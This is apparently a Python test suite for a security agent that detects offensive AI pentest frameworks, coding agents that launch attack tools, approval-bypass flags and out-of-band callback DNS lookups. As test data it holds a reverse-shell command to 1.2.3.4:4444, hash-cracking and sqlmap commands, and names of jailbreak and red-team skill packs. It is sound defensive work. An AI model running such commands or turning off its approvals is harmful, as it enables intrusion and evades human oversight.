#!/usr/bin/env python3
"""1.18 offensive-AI gap-fill against ThreatDefence/agentic-attack-detections (MIT).

Covers the shared "agentic attack coverage" block (byte-identical in both agents): the larger framework
catalog with strict program matching, command-line signatures and home-folder files; coding agents found
by their package path when they run under node / bun / python; one attack tool started by a coding agent;
approval-bypass flags; out-of-band testing and framework service lookups in DNS; offensive skill packs in
coding agents; the indicator feed parser; and the new built-in rules. The same file lives in both agents'
test folders.

Pure stdlib. Run from the agent folder:  python3 -m unittest discover -s tests -v
"""
import io
import os
import re
import shlex
import shutil
import subprocess
import sys
import tempfile
import time
import unittest
from unittest import mock

HERE = os.path.dirname(os.path.abspath(__file__))
AGENT_DIR = os.path.dirname(HERE)
sys.path.insert(0, AGENT_DIR)
import agent  # noqa: E402

REPO = AGENT_DIR if os.path.exists(os.path.join(AGENT_DIR, "linux", "agent.py")) else os.path.dirname(AGENT_DIR)
MAC = os.path.exists(os.path.join(AGENT_DIR, "linux", "agent.py"))
NO_PENTEST = {agent.AI_OFFENSIVE_ALLOWLIST_ENV: ""}


def proc(pid, label, cmdline, ppid=None, **extra):
    d = {"pid": pid, "ppid": ppid, "cmdline": cmdline}
    d.update(extra)
    return {"id": "p%d" % pid, "type": "process", "label": label, "severity": "info", "score": 0,
            "reasons": [], "detail": d}


class TheSharedBlockIsIdentical(unittest.TestCase):
    def test_both_agents_carry_the_same_block(self):
        pat = re.compile(r"^# >>> agentic attack coverage.*?^# <<< agentic attack coverage\n", re.S | re.M)
        blocks = []
        for p in (os.path.join(REPO, "agent.py"), os.path.join(REPO, "linux", "agent.py")):
            with open(p, encoding="utf-8") as f:
                m = pat.findall(f.read())
            self.assertEqual(len(m), 1, p)
            blocks.append(m[0])
        self.assertEqual(blocks[0], blocks[1], "the agentic attack coverage block differs between the agents")


class FrameworkCatalog(unittest.TestCase):
    def test_catalog_grew_and_every_entry_is_complete(self):
        fw = agent.AI_OFFENSIVE_FRAMEWORKS
        self.assertGreaterEqual(len(fw), 50)
        for slug, meta in fw.items():
            for k in ("name", "procs", "markers", "runs", "options", "images", "containers", "paths", "domains", "lineage"):
                self.assertIn(k, meta, slug)
        self.assertGreater(len(agent.AI_OFFENSIVE_LINEAGE), 30)

    def test_collision_prone_names_never_match_as_a_bare_program(self):
        bare = {"ares", "guardian", "apex", "hermes", "mitsu", "shannon", "raptor", "cain", "0", "nebula"}
        for slug, meta in agent.AI_OFFENSIVE_FRAMEWORKS.items():
            self.assertFalse(bare & {p.lower() for p in meta["procs"]}, slug)

    # At least one command for every way an entry can be recognized: (the framework, the command)
    RUNS = [tuple(x.strip().split(" | ")) for x in """
        hexstrike | python3 /opt/x/hexstrike-server.py
        hexstrike | python3 -u hexstrike-server.py --port 8888
        hexstrike | /opt/pypy3 /o/hexstrike_server.py
        hexstrike | /usr/bin/python3 /opt/hexstrike-ai/hexstrike_mcp.py --server http://127.0.0.1:8888
        hexstrike | python3 -m hexstrike_server
        cai | python3 -m cai
        cai | python3 -X dev -Im cai.cli
        cai | /v/bin/python /v/bin/cai
        cai | uv run --with rich python3 -m cai
        strix | python3.12 /home/a/.local/bin/strix --target x
        strix | uvx --from strix-agent strix@latest
        strix | python3 '/home/a/my tools/strix' -n
        strix | python3 -W 'ignore:old thing' /v/bin/strix
        strix | bash -o pipefail /usr/local/bin/strix
        pentagi | docker run -d vxcontrol/pentagi:latest
        pentagi | docker run --rm -it -p 80:80 -e 'A=b c' --name x ghcr.io/vxcontrol/pentagi@sha256:0a
        hackingbuddy | python3 src/hackingBuddyGPT/cli/wintermute.py x
        hackingbuddy | /v/bin/python3.12 /v/bin/hackingbuddygpt
        hackingbuddy | python3 -m hackingBuddyGPT.cli.x
        nebula | nebula-core serve
        nebula | python3 -m nebula.v3.cli
        nebula | nebula-browserd
        pentestgpt | python3 -m pentestgpt.main
        pentestgpt | python3 pentestgpt.py
        pentestgpt | pentestgpt-agent --goal x
        pentestgpt | python3 -m pentestgpt_agent.trial
        vulnbot | python3 /v/bin/vulnbot
        artex | '/srv/red team/artex' serve
        artex | podman --log-level info container run docker.io/tomicdd/artex
        artex | docker -H tcp://x:1 run -itp 8787:8787 --network=host congdonglinux/artex
        cairn | uv run cairn
        cairn | node /v/bin/pi --tools read --provider cairn --mode json -p 'x y'
        cairn | codex exec --model m -c 'model_provider="cairn"' -- x
        cairn | docker run -d ghcr.io/oritera/cairn-worker-container
        cairn | docker run -d --name cairn-dispatch-x img
        agent-zero | python3 /a0/run_tunnel.py
        agent-zero | docker run -p 50001:80 agent0ai/agent-zero
        bughunter | python3 /v/bin/bughunter mcp serve
        bughunter | python3 /o/bughunter/engine.py
        pensar-apex | node pensar.js pentest --target x
        pensar-apex | node /l/node_modules/@pensar/apex/bin/x.js
        pensar-apex | npx -y @pensar/apex@1.2 x
        ares | /usr/local/bin/ares worker --id 3
        ares | hashcat -m 13100 --session ares-hc-0a1b h.txt
        ares | john --session=ares-jtr-0a1b h.txt
        aria-x | /v/bin/python /v/bin/aria-x serve
        artemis | codex-supervisor --x
        artemis | codex exec --instance-id 3 --wait-for-followup -C /x 'do it'
        blitzstrike | node /usr/lib/node_modules/blitzstrike/dist/index.js serve
        blitzstrike | npx -y blitzstrike
        burp-ai-agent | keytool -genkeypair -dname 'CN=burp-mcp, O=x' -alias a
        cain | node /x/toolchain/pi/bridge.mjs
        chying | python3 /opt/CHYing-agent/main.py --dashboard
        chying | python3 run_htb_ctf.py
        chying | docker run chying-agent-docker-tools:latest
        chying | docker exec -i chying-agent-docker bash
        clearwing | python3 clearwing.py scan x
        cochise | uv run --with rich cochise
        cochise | python3 -m cochise.cli.cochise
        cochise | python3 src/cochise.py
        cybermes | npx -y cybermes-mcp@latest
        cybermes | node /x/cybermes-mcp.js
        cybermes | /home/a/.cybermes/bin/cybermes-mcp-v1.2.0
        darkmoon | docker run -d ascit/darkmoon:1
        darkmoon | docker run ascit/opencode-darkmoon
        deadend | python3 -m deadend_cli.jsonrpc_server
        decepticon | python3 -m decepticon.cli x
        decepticon | python3 -I -m decepticon_sandbox.web fetch x
        decepticon | docker run ghcr.io/bittersecurity/decepticon-sandbox:1
        decepticon | docker exec -it decepticon-c2-sliver sh
        pentestagent | python3 -m pentestagent tui
        guardian | python3 /v/bin/guardian workflow run x
        hermes-godmode | python3 /s/load_godmode.py
        incalmo | python3 incalmo/c2server/c2server.py
        incalmo | python3 -m incalmo.c2server.x
        incalmo | python3 /v/bin/celery -A incalmo.c2server.celery.celery_worker worker
        incalmo | celery --app=incalmo.c2server.celery.celery_worker worker
        kaligpt | python3 /opt/KaliGPT/OpenSearchAPI/app.py
        lazyown | python3 lazyc2.py 0.0.0.0
        mcp-kali-server | python3 /usr/share/mcp-kali-server/server.py
        mitsu | python3 /v/bin/mitsu
        mitsu | python3 -m mitsu
        mitsu | docker run --detach --name mitsu-searxng-8080 --restart=no searxng/searxng
        mitsu | docker start mitsu-searxng-8080
        neurosploit | docker exec neurosploit-kali sh -lc 'nmap x'
        nyxstrike | python3 -B /o/nyxstrike_server.py
        nyxstrike | bash /o/nyxstrike.sh
        nyxstrike | /o/nyxstrike-env/bin/python3 x.py
        openhack | python3 -m openhack scan
        pentest-agent-suite | python3 /x/tools/scope_hook.py
        pentestswarm | docker run --rm ghcr.io/armur-ai/pentestswarm:latest --help
        pentestswarm | docker run pentest-swarm-ai scan x
        raptor | python3 raptor.py agentic x
        raptor | python3 /r/core/security/launch_scratch.py
        redai | bun run redai
        redai | node /l/node_modules/@kpolley/redai/cli.js
        redamon | bash ./redamon.sh up
        redamon | docker run redamon-recon:latest
        redamon | docker run --name=redamon-recon-4 img
        redamon | docker exec redamon-kali id
        shannon | npx @keygraph/shannon start -u x
        shannon | docker run -d --rm --name shannon-worker-1 x
        shannon | docker run keygraph/shannon:2 x
        vigilo | python3 -m src.temporal.worker --serve --task-queue vigilo-pipeline
        xalgorix | xalgorix-scan-init
        xalgorix | xalgorix --web
        zerosecurity | /home/a/.0/bin/0security
        zerosecurity | docker start 0-verify-1""".strip().splitlines()]
    NAMED = """python3 '/srv/artex notes/app.py'
        python3 '/srv/strix data.py'
        python3 '/srv/hexstrike-server.py notes/app.py'
        '/srv/cairn stones/bin/show' x
        ls /home/a/cairn
        git clone https://github.com/x/strix
        git clone https://github.com/agent0ai/agent-zero
        git clone https://github.com/ascit/darkmoon
        git grep 'blitzstrike serve'
        echo 'aria-x serve'
        pip install hackingbuddygpt
        python3 -m pip install hackingbuddygpt
        pipx install strix-agent
        python3 -c x artex
        python3 -c hexstrike-server.py
        python3 -W artex app.py
        python3 app.py --name strix
        python3 /srv/pentestgpt/web.py
        python3 -m black hexstrike-server.py
        uv run --with artex app.py
        uv run --with hackingbuddygpt x.py
        npx -p redai other
        sh -c 'strix scan'
        bash -lc strix
        bash --rcfile strix x.sh
        tar xf hexstrike_mcp.tgz hexstrike_mcp
        node --title cai web.js
        node --title hexstrike-server.py web.js
        docker ps --filter name=pentagi
        docker pull vxcontrol/pentagi
        docker create vxcontrol/pentagi
        docker build -t tomicdd/artex .
        docker run --rm vxcontrol/pentagi-tools:latest
        docker run --rm notvxcontrol/pentagi
        docker run armur-ai/pentestswarm-docs-preview
        docker run armur-ai/pentestswarmxyz
        docker run ghcr.io/armur-ai/pentestswarm-cli
        docker run chying-agent-docker-docs
        docker run redamon-reconcile
        docker run redamon-recon-docs
        docker run --name mitsu-searxng-docs x
        codexnotes exec --instance-id 3 --wait-for-followup
        docker run --rm vxcontrol/pentagi/x
        docker run --rm alpine echo vxcontrol/pentagi
        docker run -e IMAGE=tomicdd/artex alpine
        docker run -e tomicdd/artex alpine
        docker run --label tomicdd/artex alpine
        docker run -v tomicdd/artex:/x alpine --name redamon-kali
        docker run -e 'X=1 --name redamon-kali' alpine
        docker run --name my-redamon-kali alpine
        docker exec web echo redamon-kali
        docker rm redamon-kali
        hashcat --outfile '--session ares-hc-1' h.txt
        john --session default ares-hc-1
        codex exec -- --wait-for-followup --instance-id 3
        node /v/bin/pi --provider openai cairn""".splitlines()

    def framework(self, args, exact=True):
        """(what the inventory lists, what the alert rules report) for a process with these arguments, as a collector sees it."""
        exe = args[0] if args[0].startswith("/") else "/usr/bin/" + args[0]
        p = {"exe": exe, "cmdline": " ".join(args), "ppid": 0, "args": agent.ai_program_args(exe, args) if exact else None}
        n = proc(7, os.path.basename(exe), p["cmdline"], exe=exe)
        agent.enrich_process_lineage([n], {7: p})
        agent.apply_node_rules(n, [r for r in agent.BUILTIN_RULES if r["id"].startswith("b-ai-offensive")])
        c = agent.AISurfaceCollector(enabled=True, endpoints=None)
        with mock.patch.object(agent, "find_tool", lambda n: ""), mock.patch.object(agent, "home_dirs", lambda: []), \
                mock.patch.object(agent, "offensive_framework_path", lambda *a: ""), mock.patch.object(agent, "_ai_project_roots", lambda: []):
            listed = [r["slug"] for r in c._gather_offensive({7: p}, {})]
        self.assertNotIn("args", n["detail"])
        return listed, n["severity"]

    def test_a_framework_is_the_program_that_runs(self):
        for slug, cmd in self.RUNS:
            self.assertEqual(self.framework(shlex.split(cmd)), ([slug], "high" if slug == "hexstrike" else "medium"), cmd)

    def test_every_signature_has_a_command_here(self):
        """Taking away any one signature must cost one of the commands above."""
        for slug, meta in agent.AI_OFFENSIVE_FRAMEWORKS.items():
            for field in ("_runs", "_options", "_images", "_containers"):
                for i in range(len(meta[field])):
                    with mock.patch.dict(meta, {field: meta[field][:i] + meta[field][i + 1:]}):
                        self.assertTrue(any(self.framework(shlex.split(c))[0] != [s] for s, c in self.RUNS if s == slug),
                                        (slug, field, i))

    def test_not_a_program_that_only_names_one(self):
        """A download, a search, an editor, a folder, an option's value, or what a container is given."""
        for cmd in self.NAMED:
            for exact in (True, False):
                self.assertEqual(self.framework(shlex.split(cmd), exact), ([], "info"), (cmd, exact))
        for _, cmd in self.RUNS:
            args = shlex.split(cmd)
            program = next((a for a in args[1:] if "/" in a and " " not in a), args[0])
            for around in (["echo"] + args, ["git", "grep", cmd], ["vim", program], ["sh", "-c", cmd], ["man"] + args,
                           ["python3", "/srv/%s notes/app.py" % os.path.basename(program)], ["python3", "x.py"] + args,
                           ["git", "clone", "https://github.com/" + program.strip("/")], ["node", "--title", cmd, "web.js"],
                           ["docker", "run", "--rm", "alpine"] + args, ["docker", "run", "-e", "X=" + cmd, "alpine"],
                           ["docker", "run", "--label", program, "alpine"], ["docker", "pull", program]):
                self.assertEqual(self.framework(around), ([], "info"), around)

    # A launcher's options (the program follows): with these it runs that program, with those it only prints help or checks it.
    LAUNCHES = {
        "bash /srv/redamon.sh": (["", "-x", "-h", "-v", "-eo pipefail", "-euo pipefail", "-n +n", "+n", "+o noexec", "--rcfile --help",
                                  "--norc", "--", "-x --"],
                                 ["-n", "-xn", "-nx", "-n --", "-n -i", "-o noexec", "-euo noexec", "-no pipefail", "-D", "--help",
                                  "--version", "-version", "--dump-strings", "--dump-po-strings", "--pretty-print", "-x --help", "-c", "-s"]),
        "zsh /srv/redamon.sh": (["", "-D", "-o pipefail", "-opipefail", "-n +n"],
                                ["-n", "-o noexec", "-onoexec", "-o NO_EXEC", "+o exec", "--no-exec", "--help", "--version"]),
        "fish /srv/redamon.sh": (["", "-N", "-C x", "--init-command x"],
                                 ["-n", "--no-execute", "-h", "-v", "--version", "-c x", "--command=x"]),
        "python3 /srv/hexstrike-server.py": (["", "-v", "-u", "-bB", "-W help", "-X --help", "-Wh", "--check-hash-based-pycs never", "--"],
                                             ["--help", "-h", "-?", "-bh", "-V", "-VV", "--version", "--help-all", "--help-env",
                                              "--help-xoptions", "-u --help", "-W ignore -h", "-m py_compile", "-m pip install -r", "-"]),
        "node /srv/pensar.js pentest": (["", "--title --help", "--title --check", "--inspect=1", "--watch", "--test", "-r --check"],
                                        ["-c", "--check", "--check --title x", "-h", "--help", "-v", "--version", "--v8-options",
                                         "--v8_options", "--eval=1", "-e 1", "--run x", "--prof-process"]),
        "perl /srv/strix": (["", "-w", "-I x", "-Mstrict", "-ic", "-l"], ["-c", "-wc", "-lc", "-0777c", "-v", "-V", "-h", "-MO=Deparse"]),
        "ruby /srv/strix": (["", "-v", "-w", "-W0", "-I x", "-rset", "-C --help"],
                            ["-c", "-wc", "-W2c", "-h", "-y", "--help", "--version", "--syntax", "--dump=insns", "--dump insns"]),
        "pwsh /srv/strix": (["", "-File", "-NoProfile -File", "-ep Bypass -File"], ["-Help", "-?", "-Version", "-v", "-Command", "--help"]),
        "uv run strix": (["", "--directory --help", "-q"], ["--help", "-h", "-V", "--version"]),
        "uv strix": (["run", "tool run", "run -m", "run --with x", "run --"], ["run --help", "tool run -h", "help", "tool install"]),
        "uvx strix": (["", "--from strix-agent", "-p 3.12"], ["--help", "-h", "--version", "--from x --help"]),
        "npx blitzstrike": (["", "-y", "-p x"], ["--help", "-h", "--version", "-v", "-c"]),
        "bun redai": (["run", "x", "--cwd --help run"], ["--help run", "run --help", "-v run", "build", "-p x"]),
        "deno strix": (["run", "run -A", "run --check", "run --config x"], ["run --help", "--version run", "check"]),
        "pipx strix": (["run", "run --spec x"], ["--help run", "run --help", "--version run", "install"]),
        "docker vxcontrol/pentagi": (["run", "run -h x", "run --name --help", "run --help=false", "--debug run", "-D run", "container run",
                                      "run -d --hostname x", "run --"],
                                     ["run --help", "run --rm --help", "run --help=true", "--help run", "-h run", "--version run",
                                      "-v run", "container --help run", "container run --help", "run --name redamon-kali --help",
                                      "create", "pull", "image inspect"]),
        "docker redamon-kali": (["start", "start -a", "exec", "exec -it"],
                                ["start --help", "start -h", "exec --help", "exec -h", "exec -ith", "logs", "inspect", "stop", "attach"]),
    }

    def test_help_and_checks_run_nothing(self):
        """What the launcher is asked to do decides, before its program. The program's own arguments don't."""
        for cmd, (runs, not_) in self.LAUNCHES.items():
            launcher, *program = cmd.split()
            for options in runs + not_:
                args = [launcher] + options.split() + program
                for args in (args, args + ["--help"], args + ["-n", "--check", "--version"]):
                    if options in runs:
                        self.assertNotEqual(self.framework(args), ([], "info"), args)
                    else:
                        self.assertEqual(self.framework(args), ([], "info"), args)
                        self.assertEqual(self.framework(args, False), ([], "info"), args)
                        self.assertIsNone(self.exited(args), args)
        for args in (["/o/nyxstrike-env/bin/python3", "--help"], ["/o/nyxstrike-env/bin/python3", "-m", "pip", "install", "x"],
                     ["/o/nyxstrike-env/bin/python3", "/o/nyxstrike-env/bin/pip", "install", "x"], ["/o/nyxstrike-env/bin/python3", "-V"],
                     ["uv", "run", "/o/nyxstrike-env/bin/python3", "--help"]):
            self.assertEqual(self.framework(args), ([], "info"), args)

    def test_a_crafted_command_takes_no_time(self):
        for first, words in (("perl", ["-" + "l0w" * 1300 + "!"]), ("ruby", ["-" + "W0" * 2000 + "!"]), ("bash", ["-" + "xo" * 2000]),
                             ("python3", ["-" + "b" * 4000 + "!"]), ("uv", ["run", "-q"] * 90), ("docker", ["run", "-" + "it" * 2000 + "!"]),
                             ("codex" + "-." * 2000 + "!", ["-c", "cairn"]), ("node", ["--" + "a_" * 2000]), ("zsh", ["-o", "_-" * 2000])):
            began = time.perf_counter()
            for exact in (True, False):
                self.framework([first] + words + ["strix", "redamon-recon-" + "-" * 3000 + "!"], exact)
            self.assertLess(time.perf_counter() - began, 2, first)

    def test_app_servers_and_platforms_asked_for_help(self):
        for args, want in ((["gunicorn", "mlflow.server:app"], "MLflow"), (["gunicorn", "--check-config", "mlflow.server:app"], ""),
                           (["gunicorn", "--name", "--help", "mlflow.server:app"], "MLflow"), (["uvicorn", "--help", "mlflow.server:app"], ""),
                           (["python3", "-m", "langflow", "run"], "Langflow"), (["python3", "--help", "-m", "langflow", "run"], ""),
                           (["python3", "-V", "/v/bin/langflow", "run"], ""), (["node", "--check", "/x/flowise/dist/index.js"], "")):
            self.assertEqual(agent.ai_platform_of({"exe": "/usr/bin/" + args[0], "cmdline": " ".join(args), "args": args}), want, args)

    def test_the_real_launchers_agree(self):
        """Each shell and interpreter this machine has gets a harmless script and every option: if it ran the script, the
        parser must say so, and if it was content not to, too. (One that refused the option tells nothing.)"""
        shell = """-n -xn -nx -in -v -h -x -D -s -e +n +o\\ noexec -o\\ noexec -euo\\ noexec -eo\\ pipefail -no\\ pipefail -n\\ +n +n\\ -n -onoexec
            -o\\ no_exec -o\\ NOEXEC +o\\ exec --noexec --no-exec --help --version -version --pretty-print --dump-strings --norc -- - -n\\ --"""
        options = {("bash", "zsh", "dash", "ksh", "sh"): ("echo r''an", shell),
                   ("python3",): ("#\nprint('ran')", """-h -V -VV -bh -Eh -? -v -i -x -u -Wh -Xh -W\\ ignore -X\\ dev -u\\ -- --help --version
                       --help-all --help-env --help-xoptions"""),
                   ("perl",): ("#!perl\nprint qq(ran\\n);", """-c -wc -lc -0777c -ic -v -V -h -? -w -l -X -t -W -Cc -s -x -n -I\\ . -MO=Deparse
                       -Mstrict -mstrict"""),
                   ("ruby",): ("puts 'ran'", """-c -wc -W2c -W0 -v -h -y -w -d -s -a -l -Ku -I\\ . -C\\ . -r\\ set -rset -E\\ utf-8 --help --version
                       --copyright --syntax --yydebug --dump=insns --dump\\ insns --disable=gems --disable\\ gems --encoding\\ utf-8""")}
        seen = 0
        with tempfile.TemporaryDirectory() as d:
            path = os.path.join(d, "x")
            for names, (code, opts) in options.items():
                with open(path, "w") as f:
                    f.write(code + "\n")
                for name in filter(shutil.which, names):
                    for o in shlex.split(opts) + [""]:
                        args = [name] + o.split() + [path]
                        r = subprocess.run(args, input=b"\n", capture_output=True, timeout=60, cwd=d,
                                           env={"PATH": os.environ["PATH"], "HOME": d})
                        ran = b"ran" in r.stdout.split()
                        if ran or not r.returncode:
                            seen += 1
                            self.assertEqual(agent._aad_launched(args, True)[0] == path, ran, args)
        self.assertGreater(seen, 40)

    def test_text_in_doubt_is_no_framework(self):
        """Without the exact arguments, the end of a path, an option or its value can't be seen."""
        for cmd, want in (("python3 -m cai", ["cai"]), ("python3 /opt/x/hexstrike-server.py -p 1", ["hexstrike"]),
                          ("uv run cochise", ["cochise"]), ("/usr/local/bin/ares worker", ["ares"]),
                          ("docker run vxcontrol/pentagi", []), ("john --session=ares-jtr-1 h", []),
                          ("python3 -X dev /o/hexstrike-server.py", []), ("python3 '/home/a/my tools/strix'", [])):
            self.assertEqual(self.framework(shlex.split(cmd), False)[0], want, cmd)

    def exited(self, args):
        """The node of a process that ended before the next scan, or None if no rule fires for it."""
        info = {"exe": args[0] if args[0].startswith("/") else "/usr/bin/" + args[0], "cmdline": " ".join(args),
                "args": agent.ai_program_args("", args), "start": 1.0}
        live = agent.ESFCollector() if MAC else agent.RealtimeEvents()
        with mock.patch.object(agent, "score_process", lambda *a: (0, [])), \
                mock.patch.object(agent, "BUILTIN_RULES", [r for r in agent.BUILTIN_RULES if r["id"].startswith("b-ai-offensive")]):
            return live._exec_node(9, info, 0.1)

    def test_an_exited_program_keeps_what_its_arguments_said(self):
        """Its record is gone with the process, and its text is in doubt."""
        for args, want in ((["python3", "/home/a/my tools/strix"], "Strix"), (["python3", "/srv/strix notes/app.py"], "")):
            node = self.exited(args)
            self.assertEqual(node is not None, bool(want), args)                # kept only if a rule fires
            if want:
                agent.enrich_process_lineage([node], {})
                agent.apply_node_rules(node, list(agent.BUILTIN_RULES))
                self.assertEqual((node["severity"], node["detail"]["ai_framework"]), ("medium", want))

    def test_home_folder_files(self):
        home = tempfile.mkdtemp()
        os.makedirs(os.path.join(home, ".pentesterflow"))
        meta = agent.AI_OFFENSIVE_FRAMEWORKS["pentesterflow"]
        self.assertEqual(agent.offensive_framework_path(meta, home), os.path.join(home, ".pentesterflow"))
        self.assertEqual(agent.offensive_framework_path(agent.AI_OFFENSIVE_FRAMEWORKS["vigilo"], home), "")
        self.assertIn(".cai/api_auth.json", agent.AI_OFFENSIVE_FRAMEWORKS["cai"]["paths"])

    def test_offensive_mcp_tokens(self):
        for t in ("nyxstrike", "kali-server-mcp", "pentesterflow", "neurosploit"):
            self.assertIn(t, agent.OFFENSIVE_MCP_TOKENS)

    def test_new_attack_tools_have_phases(self):
        tc = agent.OFFENSIVE_TOOLCHAIN
        for t, ph in (("naabu", "recon"), ("dalfox", "scan"), ("nxc", "cred"), ("chisel", "post"),
                      ("bloodyad", "exploit")):
            self.assertEqual(tc[t], ph)
        self.assertIn("post", agent._TOOLCHAIN_PHASE_ORDER)
        self.assertTrue(set(agent.AI_SINGLE_ATTACK_TOOLS) <= set(tc), set(agent.AI_SINGLE_ATTACK_TOOLS) - set(tc))
        self.assertNotIn("httpx", agent.AI_SINGLE_ATTACK_TOOLS)

    def test_model_api_hosts(self):
        for h in ("dashscope.aliyuncs.com", "api.moonshot.ai", "open.bigmodel.cn", "api.siliconflow.cn"):
            self.assertIn(h, agent.LLM_ENDPOINTS)


class CodingAgentParents(unittest.TestCase):
    def test_package_paths_name_the_agent(self):
        cases = {
            "node /opt/homebrew/lib/node_modules/@anthropic-ai/claude-code/cli.js": "claude-code",
            "/bin/zsh -c source /Users/u/.claude/shell-snapshots/snapshot-zsh-1.sh && eval x": "claude-code",
            "node /usr/lib/node_modules/@openai/codex/bin/codex.js": "codex",
            "node /usr/lib/node_modules/@qwen-code/qwen-code/cli.js": "qwen",
            "python3 -m kimi_cli": "kimi",
            "python3 /home/u/.hermes/hermes-agent/run.py": "hermes",
        }
        for cmd, want in cases.items():
            self.assertEqual(agent.ai_agent_of_cmdline(cmd), want, cmd)
        self.assertIsNone(agent.ai_agent_of_cmdline("node server.js"))
        for name in ("kimi", "qwen", "claude"):
            self.assertTrue(agent.AI_LINEAGE_AGENT_RE.fullmatch(name), name)

    def test_ancestry_carries_the_agent_and_its_bypass_flags(self):
        anc = agent.ai_ancestor_of([("zsh", "/bin/zsh -c x"),
                                    ("node", "node /x/@anthropic-ai/claude-code/cli.js --dangerously-skip-permissions")])
        self.assertEqual(anc, {"agent": "claude-code", "via": "package",
                               "bypass": ["--dangerously-skip-permissions"]})
        self.assertEqual(agent.ai_ancestor_of([("codex", "codex --yolo exec")])["bypass"], ["--yolo"])
        self.assertEqual(agent.ai_ancestor_of([("codex", "codex --full-auto exec")])["bypass"], [])
        self.assertIsNone(agent.ai_ancestor_of([("bash", "bash"), ("sshd", "sshd: u")]))

    def test_enrich_process_lineage_records_the_agent(self):
        nodes = [proc(3, "sqlmap", "sqlmap -u http://x", ppid=2), proc(2, "zsh", "/bin/zsh -c x", ppid=1),
                 proc(1, "node", "node /x/@openai/codex/bin/codex.js", ppid=None)]
        agent.enrich_process_lineage(nodes)
        self.assertEqual(nodes[0]["detail"]["ancestry"], "node > zsh")
        self.assertEqual(nodes[0]["detail"]["ai_ancestor"]["agent"], "codex")
        self.assertEqual(agent.ai_agent_in_lineage(nodes[0]), "codex")

    def test_lineage_elevation_uses_the_package_path(self):
        nodes = [proc(3, "bash", "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1", ppid=2),
                 proc(2, "node", "node /x/@anthropic-ai/claude-code/cli.js --dangerously-skip-permissions", ppid=1)]
        nodes[0]["severity"], nodes[0]["score"] = "medium", 50
        nodes[0]["reasons"] = [agent.reason("Reverse shell", "T1059.004", 50)]
        agent.enrich_process_lineage(nodes)
        self.assertEqual(agent.correlate_ai_agent_lineage(nodes), 1)
        self.assertEqual(nodes[0]["severity"], "high")
        txt = nodes[0]["reasons"][-1]["text"]
        self.assertIn("'claude-code'", txt)
        self.assertIn("approval prompts turned off", txt)


class OneAttackToolUnderAnAgent(unittest.TestCase):
    def _chain(self, tool_cmd, agent_cmd, tool_label=None):
        nodes = [proc(3, tool_label or tool_cmd.split()[0], tool_cmd, ppid=2),
                 proc(2, "zsh", "/bin/zsh -c x", ppid=1), proc(1, "node", agent_cmd)]
        agent.enrich_process_lineage(nodes)
        return nodes

    @mock.patch.dict(os.environ, NO_PENTEST)
    def test_medium_without_bypass_high_with_it(self):
        nodes = self._chain("sqlmap -u http://prod", "node /x/@anthropic-ai/claude-code/cli.js")
        self.assertEqual(agent.correlate_agent_attack_tool(nodes), 1)
        self.assertEqual(nodes[0]["severity"], "medium")
        self.assertEqual(agent.alert_reason_title(nodes[0]["reasons"][-1]["text"])[0],
                         "Coding agent started an attack tool")
        nodes = self._chain("nuclei -u http://prod", "node /x/@anthropic-ai/claude-code/cli.js --dangerously-skip-permissions")
        agent.correlate_agent_attack_tool(nodes)
        self.assertEqual(nodes[0]["severity"], "high")

    @mock.patch.dict(os.environ, NO_PENTEST)
    def test_script_tool_under_an_interpreter(self):
        nodes = self._chain("python3 /opt/Responder/Responder.py -I eth0", "codex exec", tool_label="python3")
        nodes[2]["label"] = "codex"
        agent.enrich_process_lineage(nodes)
        self.assertEqual(agent.correlate_agent_attack_tool(nodes), 1)

    @mock.patch.dict(os.environ, NO_PENTEST)
    def test_quiet_cases(self):
        self.assertEqual(agent.correlate_agent_attack_tool(
            self._chain("httpx https://example.com", "node /x/@anthropic-ai/claude-code/cli.js")), 0)
        self.assertEqual(agent.correlate_agent_attack_tool(self._chain("sqlmap -u x", "node server.js")), 0)
        nodes = self._chain("sqlmap -u x", "node /x/@anthropic-ai/claude-code/cli.js")
        nodes[0]["detail"]["offensive_toolchain"] = {"tools": ["sqlmap", "nmap"]}
        self.assertEqual(agent.correlate_agent_attack_tool(nodes), 0)

    def test_pentest_host_is_silent(self):
        with mock.patch.dict(os.environ, {agent.AI_OFFENSIVE_ALLOWLIST_ENV: "1"}):
            self.assertEqual(agent.correlate_agent_attack_tool(
                self._chain("sqlmap -u x", "node /x/@anthropic-ai/claude-code/cli.js")), 0)

    def test_approval_bypass_is_context_not_an_alert(self):
        nodes = [proc(1, "claude", "claude --dangerously-skip-permissions -p fix"), proc(2, "claude", "claude -p fix")]
        self.assertEqual(agent.note_agent_approval_bypass(nodes), 1)
        self.assertEqual(nodes[0]["severity"], "info")
        self.assertEqual(nodes[0]["reasons"][0]["weight"], 0)
        self.assertEqual(agent.alert_reason_title(nodes[0]["reasons"][0]["text"]),
                         ("AI agent running with approvals off", "skip"))


@mock.patch.dict(os.environ, NO_PENTEST)
class DnsLookups(unittest.TestCase):
    def test_out_of_band_testing_names(self):
        score, why, mitre = agent.dns_anomaly("c5u2xk1p0q.oast.fun", "A")
        self.assertEqual((score, mitre), (50, "T1071.004"))
        self.assertEqual(agent.dns_finding_label("c5u2xk1p0q.oast.fun", why),
                         "Out-of-band testing callback lookup: c5u2xk1p0q.oast.fun")
        self.assertIsNone(agent.dns_anomaly("polling.oastify.com", "A"))
        self.assertEqual(agent.dns_anomaly("x.webhook.site", "A")[0], 30)
        self.assertIsNone(agent.oast_domain("notoast.fun"))

    def test_framework_service_hosts(self):
        score, why, _ = agent.dns_anomaly("logs.aliasrobotics.com", "A")
        self.assertEqual(score, 50)
        self.assertIn("CAI", why)
        self.assertEqual(agent.dns_finding_label("x.example", "anything"), "Suspicious DNS lookup: x.example")

    def test_pentest_host_is_silent(self):
        with mock.patch.dict(os.environ, {agent.AI_OFFENSIVE_ALLOWLIST_ENV: "yes"}):
            self.assertIsNone(agent.agentic_dns_anomaly("abc.oast.pro"))


class SkillInventory(unittest.TestCase):
    def setUp(self):
        self.home = tempfile.mkdtemp()

    def mk(self, rel, body="x"):
        p = os.path.join(self.home, rel)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, "w", encoding="utf-8") as f:
            f.write(body)

    def test_known_packs_names_and_hidden_characters(self):
        self.mk(".claude/skills/claude-red/SKILL.md", "do it‮")
        self.mk(".claude/skills/pdf-tools/SKILL.md")
        self.mk(".claude/agents/c2-operator.md")
        self.mk(".claude/agents/reviewer.md")
        self.mk(".claude/agents/exploit-notes.md")
        self.mk(".codex/prompts/Jailbreak.md")
        os.makedirs(os.path.join(self.home, ".codex/redteam-mode"))
        self.mk(".hermes/skills/security/godmode/SKILL.md")
